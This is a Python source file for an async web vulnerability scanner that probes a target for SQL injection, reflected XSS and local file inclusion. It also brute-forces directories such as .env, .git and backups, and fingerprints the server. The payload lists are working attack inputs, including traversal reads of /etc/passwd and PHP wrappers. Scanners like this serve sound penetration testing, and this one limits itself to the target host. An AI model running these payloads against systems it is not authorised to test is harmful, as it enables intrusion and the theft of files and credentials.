"""
Web vulnerability scanner — SQLi, XSS, LFI, directory enumeration, tech fingerprint.

Async HTTP-based scanning with built-in rate limiting and target allowlisting.
"""
import asyncio
import hashlib
import re
import time
from dataclasses import dataclass, field
from typing import Any, ClassVar, Dict, List, Optional, Set
from urllib.parse import urljoin, urlparse

import aiohttp
from loguru import logger

from tools.base import BaseSecurityTool, ToolResult


# ═══════════════════════════════════════════════════════════════════════════════
# Payloads
# ═══════════════════════════════════════════════════════════════════════════════

SQLI_ERROR_PAYLOADS = [
    ("' OR '1'='1", "1' OR '1'='1"),
    ("' OR 1=1--", "1' OR 1=1--"),
    ('" OR 1=1--', '1" OR 1=1--'),
    ("admin'--", "admin'--"),
    ("' UNION SELECT NULL--", "1' UNION SELECT NULL--"),
]

SQLI_TIME_PAYLOADS = [
    ("' AND SLEEP(5)--", 5.0, "MySQL"),
    ("'; SELECT pg_sleep(5)--", 5.0, "PostgreSQL"),
    ("' WAITFOR DELAY '0:0:5'--", 5.0, "MSSQL"),
    ('" OR SLEEP(5)--', 5.0, "MySQL"),
    ("1' AND 1=(SELECT COUNT(*) FROM users)--", 0.2, "generic COUNT"),
]

XSS_PAYLOADS = [
    '<script>alert("xss")</script>',
    '<img src=x onerror=alert("xss")>',
    '"><script>alert(1)</script>',
    "<svg/onload=confirm(1)>",
    "javascript:alert('xss')",
    "'-alert(1)-'",
    "<body onload=alert(1)>",
]

LFI_PAYLOADS = [
    ("../../../../etc/passwd", "root:x:"),
    ("../../../../etc/hosts", "127.0.0.1"),
    ("../../../../../../etc/passwd", "root:x:"),
    ("../../../etc/passwd", "root:x:"),
    ("../../../../../../../../etc/passwd", "root:x:"),
    ("....//....//....//....//etc/passwd", "root:x:"),
    ("....//....//....//....//....//....//etc/passwd", "root:x:"),
    ("..\\..\\..\\..\\windows\\win.ini", "[fonts]"),
    ("/etc/passwd%00", "root:x:"),
    ("../../../../etc/passwd\x00", "root:x:"),
]

LFI_PHP_WRAPPERS = [
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==",
]

DIR_WORDLIST = [
    "admin", "login", "wp-admin", "wp-login.php", "administrator",
    "dashboard", "panel", "manager", "config", ".env", ".git/config",
    "backup", "backup.zip", "backup.sql", "db.sql", "dump.sql",
    "phpinfo.php", "info.php", "test.php", "api", "api/v1", "api/v2",
    "swagger", "docs", "doc", "documentation",
    "robots.txt", "sitemap.xml", ".well-known/security.txt",
    "upload", "uploads", "files", "download", "downloads",
    "images", "img", "css", "js", "static", "assets",
    "console", "debug", "trace", "status", "health", "healthcheck",
    "metrics", "prometheus", "actuator", "actuator/health",
    "jolokia", "jmx-console", "web-console",
    "phpMyAdmin", "phpmyadmin", "pma", "mysql", "dbadmin",
    "jenkins", "grafana", "kibana", "solr", "elasticsearch",
    "cgi-bin", "cgi-bin/status",
    ".htaccess", ".htpasswd", ".DS_Store", "crossdomain.xml",
    "server-status", "server-info",
    "install", "install.php", "setup", "setup.php",
    "readme.html", "readme.txt", "CHANGELOG.md", "CHANGELOG.txt",
    "config.php", "config.php.bak", "config.yml", "config.json",
    "wp-config.php", "wp-config.php.bak", "wp-content", "wp-includes",
    ".git", ".svn", ".hg", ".bzr",
    "src", "source", "app", "vendor", "node_modules",
    "logs", "log", "tmp", "temp", "cache",
    "api/users", "api/admin", "api/auth", "api/login",
    "graphql", "graphiql", "api/graphql",
    "v1", "v2", "api/v1/users", "api/v2/users",
    "users", "user", "account", "profile",
    "register", "signup", "signin", "auth", "login", "logout",
    "reset", "forgot", "password", "change-password",
    "admin/users", "admin/login", "admin/dashboard",
    "wp-json", "wp-json/wp/v2/users", "wp-content/uploads",
    "sites", "site", "blog", "news", "articles",
    "search", "query", "find",
    "cron", "job", "tasks", "queue",
    "webdav", "webdav/", "owa", "ecp",
    "remote", "rpc", "soap", "wsdl",
    "invoker/JMXInvokerServlet", "invoker/EJBInvokerServlet",
    "jmxrmi", "jndi", "rmi",
    # DVWA / deliberately vulnerable apps
    "vulnerabilities", "vulnerabilities/fi", "vulnerabilities/sqli",
    "vulnerabilities/xss_r", "vulnerabilities/xss_s", "vulnerabilities/xss_d",
    "vulnerabilities/exec", "vulnerabilities/upload", "vulnerabilities/brute",
    "vulnerabilities/csrf", "vulnerabilities/captcha",
    "vulnerabilities/sqli_blind", "vulnerabilities/weak_id",
    "vulnerabilities/csp", "vulnerabilities/javascript",
    "vulnerabilities/open_redirect", "vulnerabilities/cryptography",
    # more web app paths
    "mutillidae", "bWAPP", "bwapp", "dvwa", "webgoat", "WebGoat",
    "shell", "cmd", "exec", "command", "cmd.php", "shell.php",
    ".git/HEAD", ".git/index", ".svn/entries", ".svn/wc.db",
    "phpunit", "vendor/phpunit", "composer.json", "composer.lock",
    "package.json", "package-lock.json", "yarn.lock",
    "Dockerfile", "docker-compose.yml", ".dockerignore",
    "server-status?auto", "proxy", "tunnel",
]

TECH_FINGERPRINT_PATHS = [
    "/", "/favicon.ico", "/robots.txt",
]

TECH_HEADERS = {
    "Server": "server",
    "X-Powered-By": "x_powered_by",
    "Set-Cookie": "cookies",
    "X-AspNet-Version": "aspnet_version",
    "X-Generator": "generator",
    "X-Drupal-Cache": "drupal",
}

TECH_FAVICON_HASHES = {
    "f420dc2c7d90d7873a90d82acf552b1e": "Apache Tomcat",
    "3171c8cbff19eaa1e3ed2f921ad34ab8": "nginx",
    "c2ef0b8b09c57422c4e4c8c7c1e7b4be": "Jenkins",
}

# ═══════════════════════════════════════════════════════════════════════════════
# Data classes
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class VulnFinding:
    vuln_type: str          # "sqli" | "xss" | "lfi" | "rfi" | "info_leak"
    url: str
    param: str = ""
    payload: str = ""
    evidence: str = ""
    severity: str = "high"
    confidence: float = 0.5

    def to_dict(self) -> Dict[str, Any]:
        return {
            "type": self.vuln_type, "url": self.url, "param": self.param,
            "payload": self.payload, "evidence": self.evidence[:500],
            "severity": self.severity, "confidence": self.confidence,
        }


@dataclass
class TechFingerprint:
    url: str
    server: str = ""
    x_powered_by: str = ""
    framework_hints: List[str] = field(default_factory=list)
    headers: Dict[str, str] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        result: Dict[str, Any] = {"url": self.url}
        if self.server:
            result["server"] = self.server
        if self.x_powered_by:
            result["x_powered_by"] = self.x_powered_by
        if self.framework_hints:
            result["framework_hints"] = self.framework_hints
        result["headers"] = self.headers
        return result


@dataclass
class ScanResult:
    url: str
    findings: List[VulnFinding] = field(default_factory=list)
    directories_found: List[str] = field(default_factory=list)
    fingerprint: Optional[TechFingerprint] = None
    total_requests: int = 0
    duration_sec: float = 0.0

    def to_summary(self) -> str:
        parts = [f"=== Web Scan: {self.url} ==="]
        if self.fingerprint:
            fp = self.fingerprint
            parts.append(f"[fingerprint] Server: {fp.server or 'unknown'}, "
                         f"X-Powered-By: {fp.x_powered_by or 'unknown'}")
            if fp.framework_hints:
                parts.append(f"[fingerprint] Hints: {', '.join(fp.framework_hints)}")
        if self.directories_found:
            parts.append(f"[dir] {len(self.directories_found)} paths discovered:")
            for d in self.directories_found[:30]:
                parts.append(f"  {d}")
        if self.findings:
            parts.append(f"[vuln] {len(self.findings)} finding(s):")
            for f in self.findings:
                conf_pct = int(f.confidence * 100)
                parts.append(f"  [{f.severity.upper()}] {f.vuln_type} {f.url} "
                             f"(confidence: {conf_pct}%) — {f.evidence[:200]}")
        if not self.findings and not self.directories_found:
            parts.append("[-] No findings.")
        return "\n".join(parts)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "url": self.url,
            "findings": [f.to_dict() for f in self.findings],
            "directories_found": self.directories_found,
            "fingerprint": self.fingerprint.to_dict() if self.fingerprint else None,
            "total_requests": self.total_requests,
            "duration_sec": self.duration_sec,
        }


# ═══════════════════════════════════════════════════════════════════════════════
# Scanner
# ═══════════════════════════════════════════════════════════════════════════════

class WebVulnScanner(BaseSecurityTool):
    tool_name: ClassVar[str] = "web_scanner"
    category: ClassVar[str] = "scanner"
    description: ClassVar[str] = (
        "Async web vulnerability scanner: SQLi (time/error-based), "
        "reflected XSS, directory brute-force, tech fingerprint."
    )

    def __init__(
        self,
        rate_delay: float = 0.5,
        max_requests: int = 500,
        request_timeout: int = 15,
    ) -> None:
        self.rate_delay = rate_delay
        self.max_requests = max_requests
        self.request_timeout = request_timeout
        self._request_count = 0
        self._allowed_hosts: Set[str] = set()

    # ── public API ───────────────────────────────────────────────────────

    async def execute(
        self,
        target_url: str,
        *,
        scan_sqli: bool = True,
        scan_xss: bool = True,
        scan_lfi: bool = True,
        scan_dirs: bool = True,
        scan_fingerprint: bool = True,
        **kwargs: Any,
    ) -> ToolResult:
        """
        Run a full web vulnerability scan against *target_url*.

        Validates that all requests stay within the allowed target origin.
        """
        self._request_count = 0
        parsed = urlparse(target_url)
        self._allowed_hosts = {parsed.hostname or ""}

        if not self._allowed_hosts or not target_url.startswith(("http://", "https://")):
            return ToolResult(
                success=False,
                tool_name=self.tool_name,
                target=target_url,
                summary="Invalid or missing target URL",
                error="target_url must start with http:// or https://",
            )

        t0 = time.perf_counter()
        findings: List[VulnFinding] = []
        dirs_found: List[str] = []
        fingerprint: Optional[TechFingerprint] = None

        # Quick connectivity probe — fast-fail if target is unreachable
        reachable, probe_error = await self._probe_target(target_url)
        if not reachable:
            return ToolResult(
                success=False,
                tool_name=self.tool_name,
                target=target_url,
                output=f"Target unreachable: {probe_error}",
                error=probe_error,
            )

        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=self.request_timeout),
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; rv:120.0) PentestScanner/1.0"},
            connector=aiohttp.TCPConnector(limit=10, ssl=False),
        ) as session:
            # 1. Tech fingerprint (first — non-intrusive)
            if scan_fingerprint:
                fingerprint = await self._fingerprint(session, target_url)

            # 2. Directory brute-force
            dir_tuples: list = []
            if scan_dirs:
                dir_tuples = await self._dir_bruteforce(session, target_url)
            dirs_found = [d[0] for d in dir_tuples]  # display strings for report

            # URLs to scan: target + discovered subdirectories
            scan_urls = {target_url}
            for _, full_url in dir_tuples:
                scan_urls.add(full_url)

            # 3. SQLi — test all discovered URLs
            if scan_sqli:
                for url in scan_urls:
                    sqli_findings = await self._scan_sqli(session, url)
                    findings.extend(sqli_findings)

            # 4. XSS — test all discovered URLs
            if scan_xss:
                for url in scan_urls:
                    xss_findings = await self._scan_xss(session, url)
                    findings.extend(xss_findings)

            # 5. LFI — test all discovered URLs
            logger.info(f"[web_scanner] scan_lfi={scan_lfi} target_url={target_url} scan_urls={len(scan_urls)}")
            if scan_lfi:
                for url in scan_urls:
                    lfi_findings = await self._scan_lfi(session, url)
                    findings.extend(lfi_findings)

        duration = time.perf_counter() - t0
        result = ScanResult(
            url=target_url,
            findings=findings,
            directories_found=dirs_found,
            fingerprint=fingerprint,
            total_requests=self._request_count,
            duration_sec=duration,
        )

        logger.info(
            f"[web_scanner] {target_url}: {len(findings)} vulns, "
            f"{len(dirs_found)} paths, {self._request_count} req, {duration:.1f}s"
        )

        return ToolResult(
            success=True,
            tool_name=self.tool_name,
            target=target_url,
            output=result.to_summary(),
            metadata=result.to_dict() if hasattr(result, 'to_dict') else {},
            duration_ms=duration * 1000,
        )

    # ── tech fingerprint ─────────────────────────────────────────────────

    async def _fingerprint(
        self, session: aiohttp.ClientSession, base_url: str
    ) -> TechFingerprint:
        fp = TechFingerprint(url=base_url)
        headers: Dict[str, str] = {}

        try:
            resp = await self._get(session, base_url)
            if resp is None:
                return fp

            for header_name, attr_key in TECH_HEADERS.items():
                if header_name in resp.headers:
                    val = resp.headers[header_name]
                    headers[header_name] = val
                    if attr_key == "server":
                        fp.server = val
                    elif attr_key == "x_powered_by":
                        fp.x_powered_by = val

            fp.headers = headers

            # Framework hints from headers
            body = (await resp.text())[:5000]
            framework_hints = _detect_framework(body, headers)
            fp.framework_hints = framework_hints

        except Exception as exc:
            logger.debug(f"[web_scanner] fingerprint error: {exc}")

        return fp

    # ── SQLi scan ────────────────────────────────────────────────────────

    async def _scan_sqli(
        self, session: aiohttp.ClientSession, base_url: str
    ) -> List[VulnFinding]:
        findings: List[VulnFinding] = []
        test_urls = _derive_test_urls(base_url)

        if not test_urls:
            return []

        # Baseline timing
        baseline = 0.0
        try:
            t0 = time.perf_counter()
            await self._get(session, base_url)
            baseline = time.perf_counter() - t0
        except Exception:
            pass

        for test_url, param_name in test_urls:
            # Error-based
            for payload, full_payload in SQLI_ERROR_PAYLOADS:
                if self._request_count >= self.max_requests:
                    break
                try:
                    resp = await self._get(session, _inject_param(test_url, full_payload))
                    if resp is None:
                        continue
                    body = await resp.text()
                    error_hit = _check_sqli_error(body)
                    if error_hit:
                        findings.append(VulnFinding(
                            vuln_type="sqli", url=test_url, param=param_name,
                            payload=full_payload, evidence=error_hit,
                            severity="high", confidence=0.8,
                        ))
                        break
                except Exception:
                    continue

            # Time-based (only if no error-based found for this param)
            if not any(f.url == test_url and f.param == param_name for f in findings):
                for payload, threshold, db_type in SQLI_TIME_PAYLOADS:
                    if self._request_count >= self.max_requests:
                        break
                    try:
                        t0 = time.perf_counter()
                        await self._get(session, _inject_param(test_url, payload))
                        elapsed = time.perf_counter() - t0
                        if elapsed > baseline + threshold:
                            findings.append(VulnFinding(
                                vuln_type="sqli", url=test_url, param=param_name,
                                payload=payload, evidence=f"Time delay {elapsed:.1f}s (baseline {baseline:.1f}s) → {db_type}",
                                severity="high", confidence=0.7,
                            ))
                            break
                    except Exception:
                        continue

        return findings

    # ── XSS scan ─────────────────────────────────────────────────────────

    async def _scan_xss(
        self, session: aiohttp.ClientSession, base_url: str
    ) -> List[VulnFinding]:
        findings: List[VulnFinding] = []
        test_urls = _derive_test_urls(base_url)
        if not test_urls:
            return []

        for test_url, param_name in test_urls:
            for payload in XSS_PAYLOADS:
                if self._request_count >= self.max_requests:
                    break
                try:
                    injected = _inject_param(test_url, payload)
                    resp = await self._get(session, injected)
                    if resp is None:
                        continue
                    body = await resp.text()
                    # Reflection check: payload appears unsanitized in response
                    if payload in body:
                        findings.append(VulnFinding(
                            vuln_type="xss", url=test_url, param=param_name,
                            payload=payload,
                            evidence=f"Payload reflected unsanitized in response body",
                            severity="medium", confidence=0.6,
                        ))
                        break
                except Exception:
                    continue

        return findings

    # ── LFI / path-traversal scan ─────────────────────────────────────────

    # Error strings that indicate the payload was blocked/not executed
    _LFI_ERROR_SIGNATURES = [
        "ERROR: File not found!",
        "failed to open stream",
        "No such file or directory",
        "Warning: include(",
        "Warning: require(",
    ]

    async def _scan_lfi(
        self, session: aiohttp.ClientSession, base_url: str
    ) -> List[VulnFinding]:
        logger.info(f"[web_scanner] _scan_lfi ENTER base_url={base_url}")
        findings: List[VulnFinding] = []
        test_urls = _derive_lfi_test_urls(base_url)
        logger.info(f"[web_scanner] _scan_lfi test_urls={test_urls}")
        if not test_urls:
            return []

        for test_url, param_name in test_urls:
            # Path traversal payloads with expected signatures
            for payload, signature in LFI_PAYLOADS:
                if self._request_count >= self.max_requests:
                    break
                try:
                    injected = _inject_param(test_url, payload)
                    resp = await self._get(session, injected)
                    if resp is None or resp.status != 200:
                        continue
                    body = await resp.text()
                    if any(err in body for err in self._LFI_ERROR_SIGNATURES):
                        continue
                    if signature in body:
                        findings.append(VulnFinding(
                            vuln_type="lfi", url=test_url, param=param_name,
                            payload=payload,
                            evidence=f"File content leaked — found '{signature}' in response",
                            severity="high", confidence=0.9,
                        ))
                        break  # found, move to next param
                except Exception:
                    continue

            # PHP wrappers
            if not any(f.url == test_url and f.param == param_name for f in findings):
                for wrapper in LFI_PHP_WRAPPERS:
                    if self._request_count >= self.max_requests:
                        break
                    try:
                        injected = _inject_param(test_url, wrapper)
                        resp = await self._get(session, injected)
                        if resp is None or resp.status != 200:
                            continue
                        body = await resp.text()
                        if any(err in body for err in self._LFI_ERROR_SIGNATURES):
                            continue
                        # PHP filter base64 response is long base64 string
                        if "php://filter" in wrapper:
                            if re.search(r"[A-Za-z0-9+/]{100,}", body):
                                findings.append(VulnFinding(
                                    vuln_type="lfi", url=test_url, param=param_name,
                                    payload=wrapper,
                                    evidence="PHP filter wrapper returned base64-encoded source",
                                    severity="high", confidence=0.85,
                                ))
                                break
                        elif "php://input" in wrapper:
                            findings.append(VulnFinding(
                                vuln_type="lfi", url=test_url, param=param_name,
                                payload=wrapper,
                                evidence="PHP input wrapper accepted and executed",
                                severity="medium", confidence=0.6,
                            ))
                    except Exception:
                        continue

        return findings

    # ── directory brute-force ────────────────────────────────────────────

    async def _dir_bruteforce(
        self, session: aiohttp.ClientSession, base_url: str
    ) -> List[tuple[str, str]]:
        """Returns list of (display_string, full_url) for each discovered path."""
        found: List[tuple[str, str]] = []
        base = base_url.rstrip("/")

        for path in DIR_WORDLIST:
            if self._request_count >= self.max_requests:
                break
            url = f"{base}/{path.lstrip('/')}"
            try:
                resp = await self._head(session, url)
                if resp and resp.status in (200, 301, 302, 403):
                    found.append((f"{path} [{resp.status}]", url))
            except Exception:
                continue

        return found

    # ── HTTP helpers ─────────────────────────────────────────────────────

    async def _get(self, session: aiohttp.ClientSession, url: str) -> Optional[aiohttp.ClientResponse]:
        if not self._check_host(url):
            return None
        await asyncio.sleep(self.rate_delay)
        self._request_count += 1
        try:
            return await session.get(url, allow_redirects=True)
        except (aiohttp.ClientError, asyncio.TimeoutError) as exc:
            logger.debug(f"[web_scanner] GET {url}: {exc}")
            return None

    async def _head(self, session: aiohttp.ClientSession, url: str) -> Optional[aiohttp.ClientResponse]:
        if not self._check_host(url):
            return None
        await asyncio.sleep(self.rate_delay * 0.5)  # HEAD is lighter
        self._request_count += 1
        try:
            return await session.head(url, allow_redirects=True)
        except (aiohttp.ClientError, asyncio.TimeoutError) as exc:
            logger.debug(f"[web_scanner] HEAD {url}: {exc}")
            return None

    def _check_host(self, url: str) -> bool:
        """Ensure URL is within the allowed target origin."""
        parsed = urlparse(url)
        if parsed.hostname not in self._allowed_hosts:
            logger.debug(f"[web_scanner] blocked cross-origin: {url}")
            return False
        return True

    async def _probe_target(self, url: str) -> tuple:
        """Quickly check if the target is reachable (3s timeout). Returns (reachable, error)."""
        try:
            probe_timeout = aiohttp.ClientTimeout(total=3, connect=2)
            async with aiohttp.ClientSession(timeout=probe_timeout) as s:
                resp = await s.head(url, allow_redirects=True)
                return True, ""
        except asyncio.TimeoutError:
            return False, "Connection timed out after 3s"
        except aiohttp.ClientConnectorError as exc:
            return False, f"Connection refused: {exc.os_error}" if hasattr(exc, 'os_error') else f"Connection failed: {exc}"
        except Exception as exc:
            return False, f"Probe failed: {exc}"


# ═══════════════════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════════════════

LFI_PARAM_NAMES = ["page", "file", "path", "include", "filename", "dir"]


def _derive_test_urls(base_url: str) -> List[tuple]:
    """Extract URL + param pairs from existing query params. Returns (url, param_name) tuples."""
    parsed = urlparse(base_url)
    if not parsed.query:
        return []

    from urllib.parse import parse_qs
    results = []
    params = parse_qs(parsed.query)
    for key in params:
        results.append((base_url, key))
    return results


def _derive_lfi_test_urls(base_url: str) -> List[tuple]:
    """Like _derive_test_urls but for LFI: if no query params, append common
    LFI-vulnerable parameter names (page, file, path, etc.) to the URL."""
    results = _derive_test_urls(base_url)
    if not results:
        base = base_url.rstrip("?&")
        for name in LFI_PARAM_NAMES:
            results.append((f"{base}?{name}=test", name))
    return results


def _inject_param(url: str, payload: str) -> str:
    """Replace the value of each query param with *payload*."""
    parsed = urlparse(url)
    from urllib.parse import parse_qsl, urlencode
    params = [(k, payload) for k, v in parse_qsl(parsed.query)]
    new_query = urlencode(params)
    return parsed._replace(query=new_query).geturl()


SQLI_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_fetch",
    r"valid MySQL result",
    r"PostgreSQL.*ERROR",
    r"Warning.*\Wpg_\w+",
    r"Microsoft OLE DB.*SQL Server",
    r"Driver.*SQL Server",
    r"ODBC SQL Server Driver",
    r"SQLite.*ERROR",
    r"ORA-\d{5}",
    r"DB2 SQL Error",
    r"Dynamic SQL Error",
    r"Unclosed quotation mark",
    r"Unknown column",
    r"Incorrect syntax near",
]


def _check_sqli_error(body: str) -> str:
    """Return the matching error message or empty string."""
    for pat in SQLI_ERROR_PATTERNS:
        m = re.search(pat, body, re.IGNORECASE)
        if m:
            return m.group(0)
    return ""


def _detect_framework(body: str, headers: Dict[str, str]) -> List[str]:
    hints: List[str] = []
    body_lower = body.lower()

    checks = {
        "WordPress": "/wp-content/" in body or "wp-json" in body,
        "Django": "csrfmiddlewaretoken" in body,
        "Laravel": "laravel_session" in headers.get("Set-Cookie", "").lower(),
        "Ruby on Rails": "_rails-" in body,
        "ASP.NET": "__VIEWSTATE" in body or "asp.net" in headers.get("X-Powered-By", "").lower(),
        "Spring Boot": "whitelabel error page" in body_lower,
        "Express": "x-powered-by" in headers and "express" in headers.get("X-Powered-By", "").lower(),
        "PHP": "x-powered-by" in headers and "php" in headers.get("X-Powered-By", "").lower(),
        "React": 'id="root"' in body and "/static/js/" in body,
        "Vue.js": '<div id="app"' in body,
        "jQuery": "jquery" in body_lower,
        "Bootstrap": "bootstrap" in body_lower,
        "Jenkins": "jenkins" in body_lower or headers.get("X-Jenkins"),
        "Grafana": "grafana-app" in body_lower,
        "Tomcat": "apache tomcat" in body_lower,
        "Nginx": "nginx" in headers.get("Server", "").lower(),
        "Apache": "apache" in headers.get("Server", "").lower(),
    }

    for name, check in checks.items():
        if check:
            hints.append(name)

    return hints
